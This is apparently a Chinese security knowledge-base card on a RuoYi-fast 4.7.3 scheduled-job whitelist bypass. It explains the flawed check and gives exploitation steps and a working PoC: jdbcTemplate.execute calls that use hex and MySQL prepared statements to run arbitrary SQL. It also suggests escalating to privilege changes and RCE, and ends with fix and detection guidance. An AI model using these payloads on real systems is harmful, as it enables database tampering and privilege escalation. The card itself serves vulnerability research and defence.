---
id: web-java-framework-ruoyi-473-job-bean-jdbctemplate-arbitrary-sql
title: RuoYi-fast 4.7.3 定时任务白名单只查全限定类名：Bean 名 jdbcTemplate 绕过黑白名单调 execute 执行任意 SQL，并用 MySQL 预处理 + hex 规避参数截断
type: scenario
domain: web
path: web/java/framework
technique: ruoyi-473-job-bean-name-whitelist-bypass-jdbctemplate-sql
aliases:
- RuoYi 4.7.3 定时任务绕过
- 若依 Bean 名绕过白名单
- jdbcTemplate.execute 任意 SQL
- invokeTarget Bean 白名单绕过
- 定时任务参数截断绕过
- MySQL prepare hex 绕过括号
tags:
- java
- ruoyi
- quartz
- scheduled-job
- whitelist-bypass
- jdbctemplate
- sqli
- arbitrary-sql
- invoke-target
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
affected_versions: RuoYi-fast 4.7.3（原文分析版本；原文未给出完整影响区间）
verification:
  verified_by: verifier-V825
  verified_at: '2026-11-15T17:44:30+08:00'
  notes: 已对照原文 content.md 与全部36图核对：img04/05 AbstractQuartzJob.execute 模板方法；img06 QuartzJobExecution.doExecute→JobInvokeUtil.invokeMethod；img07-13 getBeanName/getMethodName/getMethodParams（substringBetween 第一个'('与第一个')'）、参数类型白名单（String/Boolean/Long/Double/Integer）、isValidClassName countMatches('.')>1；img14/15 Bean 分支 SpringUtils.getBean vs Class.forName；img16 addSave 黑名单+白名单；img19 JOB_ERROR_STR；img20 whiteList 对 count<=1 直接 return true；img25-26 actuator /beans 发现 jdbcTemplate 与 execute(String)/update(String)；img27-31 hex/set/prepare/execute 与 (7,7) 插入；img33/34/35 三次 invokeTarget 后 sys_user_role 出现 (8,8)；img36 修复 diff 按 Bean 包名校验。卡片原理、PoC、参数截断绕过与原文一致。版本按原文分析版本 RuoYi-fast 4.7.3 标记并注明未给完整区间（与既有 4.7.8 卡约定一致），非猜测区间。dedup 与 4.7.8 createTable 卡为不同版本/白名单缺陷/Bean gadget，成立。未验证点：未本机复现。
---

## 一句话结论

RuoYi-fast 4.7.3 新增/修改定时任务时，`ScheduleUtils.whiteList()` 只在 `invokeTarget` 的类名部分含多于一个 `.`（即全限定类名形式）时才执行白名单校验，短 Bean 名（不含 `.`）直接 `return true` 放行，且黑名单只做字符串包含匹配；因此管理员可提交 `jdbcTemplate.execute("...")` 这种「Spring 容器 Bean 名」形式的调用目标，反射调用 `JdbcTemplate#execute(String)` 执行任意 SQL。方法参数解析只取第一个 `(` 到第一个 `)` 之间的内容，可通过 MySQL 预处理语句 + hex 编码让每条 SQL 都不含 `)`，从而绕过截断执行任意语句（原文实测向 `sys_user_role` 插入数据）。

## 原理

- **执行链**：Quartz 触发 `AbstractQuartzJob.execute()`（模板方法，依次 `before`/`doExecute`/`after`）→ `QuartzJobExecution.doExecute()` → `JobInvokeUtil.invokeMethod(job)`，从数据库中的 `invoke_target` 字符串解析并反射调用。
- **invokeTarget 解析**：`getBeanName` 取第一个 `(` 前、最后一个 `.` 前的部分；`getMethodName` 取第一个 `(` 前、最后一个 `.` 后的部分；`getMethodParams` 用 `StringUtils.substringBetween(invokeTarget, "(", ")")` 取**第一个** `(` 与**第一个** `)` 之间的字符串，再按「引号外逗号」切分。参数类型仅支持 String（引号包裹）、Boolean（true/false）、Long（L 后缀）、Double（D 后缀）、Integer（其余）。
- **Bean 与类两条分支**：`isValidClassName` 判断 `countMatches(invokeTarget, ".") > 1`；不满足（含 Bean 名，如 `jdbcTemplate`，零个点）走 `SpringUtils.getBean(beanName)` 从 Spring 容器取对象；满足则 `Class.forName(beanName).newInstance()`（要求无参构造）。方法用 `getDeclaredMethod` 获取，未调用 `setAccessible(true)`，因此只能调 public 方法。
- **黑白名单的真实逻辑**：`JobController.addSave` 依次检查 cron、`rmi:`/`ldap:`/`ldaps:`/`http(s)` 协议、黑名单 `JOB_ERROR_STR`（`java.net.URL`、`javax.naming.InitialContext`、`org.yaml.snakeyaml`、`org.springframework`、`com.ruoyi.common.utils.file`，`containsAnyIgnoreCase` 字符串包含），最后调用 `ScheduleUtils.whiteList(invokeTarget)`：
  ```java
  String packageName = StringUtils.substringBefore(invokeTarget, "(");
  int count = StringUtils.countMatches(packageName, ".");
  if (count > 1) {
      return StringUtils.containsAnyIgnoreCase(invokeTarget, Constants.JOB_WHITELIST_STR);
  }
  return true;   // 短 Bean 名直接放行，未做任何校验
  ```
  即：只有全限定类名形式才要求命中 `com.ruoyi` 白名单；`jdbcTemplate.execute(...)` 的类名部分 `jdbcTemplate` 不含点，直接放行；同时整串不含黑名单关键字（没有 `org.springframework` 字面量），黑名单也拦不住。
- **为什么能执行任意 SQL**：`JdbcTemplate` 是 Spring Boot 自动配置的 Bean（`org.springframework.jdbc.core.JdbcTemplate`），其父接口 `JdbcOperations` 的 `execute(String)`、`update(String)` 均为 public，参数正好是 String，满足反射调用条件；`execute` 会直接把传入字符串交给 JDBC 执行。
- **参数截断及绕过**：参数取到第一个 `)` 即止，`jdbcTemplate.execute("insert into sys_user_role values(7,7);")` 得到的参数会被截成 `"insert into sys_user_role values(7,7`（残缺 SQL）。让参数中不出现 `)` 即可：把目标语句 hex 编码，用 MySQL 会话变量 + 预处理执行——`set @t5 = 0x<hex>;`、`prepare t5 from @t5;`、`execute t5;` 三条语句都不含 `)`，分别作为三个 invokeTarget 提交/执行，即可完整执行原 SQL（借自强网杯 2019「随便注」的 hex + 预处理技巧）。
- **危害路径**：任意 SQL 可以读写 `sys_job.invoke_target`（进而写入黑名单禁止的危险调用目标，衔接 SnakeYAML/JNDI RCE）、读写用户表提权、配合 `INTO OUTFILE` 写文件等；原文只验证到数据写入。

## 触发条件

- 目标为 RuoYi-fast 4.7.3（原文分析版本；修复见后文，其他版本需按代码确认）。
- 攻击者拥有定时任务新增/修改/立即执行权限（管理员或授予 `monitor:job:*` 的角色）。
- 应用使用 Spring Boot 且容器中存在 `jdbcTemplate` 等可执行 SQL/命令的 Bean，方法是 public、参数为简单类型。
- 目标数据库为 MySQL（预处理 + hex 依赖 MySQL 语法；其他数据库需换等价的无 `)` 语句）。
- 需要能看到或枚举可用 Bean：原文通过临时引入 `spring-boot-starter-actuator` 并暴露 `/beans` 端点枚举；实战中也可从源码/依赖推断常见 Bean 名。

## 利用步骤

1. 以管理员登录后台 → 系统监控 → 定时任务，确认可新增任务与「立即执行」。
2. 确定目标 Bean：`jdbcTemplate`（`org.springframework.jdbc.core.JdbcTemplate`），public 方法 `execute(String)` / `update(String)`。
3. 将目标 SQL hex 编码，例如 `insert into sys_user_role values(8,8);` → `0x696E736572742...293B`。
4. 新增/修改任务，任务名称任意，调用目标字符串填 `jdbcTemplate.execute("set @t5 = 0x...;")`；执行策略选「立即执行」，保存后执行。
5. 依次把调用目标改为 `jdbcTemplate.execute("prepare t5 from @t5;")`、`jdbcTemplate.execute("execute t5;")` 并各执行一次（同一任务的 Bean/方法不变，仅参数变化）。
6. 到数据库验证效果（原文 `select * from sys_user_role` 出现新行 (8,8)）。
7. 进阶：用任意 SQL 改写 `sys_job.invoke_target` 写入黑名单危险调用并使用该任务触发，或改用户口令/角色表提权。

## PoC

```text
# 1) 计算 hex（MySQL）
select hex('insert into sys_user_role values(8,8);');
# 0x696E7365727420696E746F207379735F757365725F726F6C652076616C75657328382C38293B

# 2) 定时任务「调用目标字符串」三次提交（每次保存后点立即执行）
jdbcTemplate.execute("set @t5 = 0x696E7365727420696E746F207379735F757365725F726F6C652076616C75657328382C38293B")
jdbcTemplate.execute("prepare t5 from @t5;")
jdbcTemplate.execute("execute t5;")

# 3) 验证
select * from sys_user_role;   # 新增 user_id=8, role_id=8
```

原文通过后台 UI 修改任务（任务名=1，cron `0/10 * * * * ?`，执行策略=立即执行，并发=禁止，状态=暂停），依次执行上述三条调用目标后数据库出现新行，证明任意 SQL 执行成功。

## 变体与关联

- **白名单内其它 Bean**：凡容器中 public 方法、参数为 String/Integer/Long/Boolean/Double 的 Bean 均可被调用（文件读写、HTTP 客户端、脚本引擎等），例如 `ruoYiConfig.setProfile(...)` 改写上传目录后配合下载接口任意文件读取（[[web-java-framework-ruoyi-setprofile-download-resource-arbitrary-read]]，CVE-2023-27025）。
- **同一功能其它版本/ gadget**：4.7.8 的白名单已放行 `com.ruoyi` 类，可用 `GenTableServiceImpl.createTable` 的 MyBatis `${}` 注入改写 `sys_job` 再 RCE（[[web-java-rce-ruoyi-478-createtable-sqli-job-invoketarget-bypass]]）；本卡是更早版本「Bean 名不校验」路径，sink 为 `JdbcTemplate`。
- **参数解析限制的通用绕过**：任何按第一个 `(`/`)` 截取参数的 invokeTarget 类反射入口，都可用「参数内不出现 `)`」的构造（hex、预处理、CHR 拼接、十六进制标识符等）绕过；原文的技巧来自 CTF 强网杯 2019「随便注」。
- **注意**：MySQL 预处理语句是会话级的，JdbcTemplate 从连接池取连接时多次 `execute` 可能落到不同连接；原文环境连续执行成功，实战中需按连接复用情况调整（例如合并为单条无括号语句或选择不依赖会话的写法）。
- **关联**：RuoYi 定时任务反射入口的其它利用见 [[web-java-rce-ruoyi-job-invoke-target-reflection-snakeyaml]]、[[web-java-rce-ruoyi-job-invoke-initialcontext-jndi-ldap-rce]]。

## 检测与防御

- **修复白名单逻辑**：`whiteList` 不能对短 Bean 名直接 `return true`；原文修复 diff 为先用 `SpringUtils.getBean(StringUtils.split(invokeTarget, ".")[0])` 取出 Bean，再用 `obj.getClass().getPackage().getName()` 与白名单比较（同时仍需黑名单兜底）。
- **执行侧强校验**：在 `JobInvokeUtil.invokeMethod` 对最终调用的类/Bean 与方法做白名单，不只依赖 addSave；禁止 `JdbcTemplate`、`RuoYiConfig`、HTTP/脚本类等危险 Bean 进入任务调度。
- **权限与审计**：限制定时任务管理权限（`monitor:job:*`），审计 `sys_job` 的异常修改与「立即执行」操作；监控 invokeTarget 中出现 `jdbcTemplate`、`execute(`、`prepare`、长 hex 串等特征。
- **检测**：定时任务日志出现对 `JdbcTemplate#execute/update` 的调用；数据库出现非业务来源的 SQL 变更；必要时在 `ScheduleUtils.whiteList` 与 `JobInvokeUtil` 增加调用日志告警。
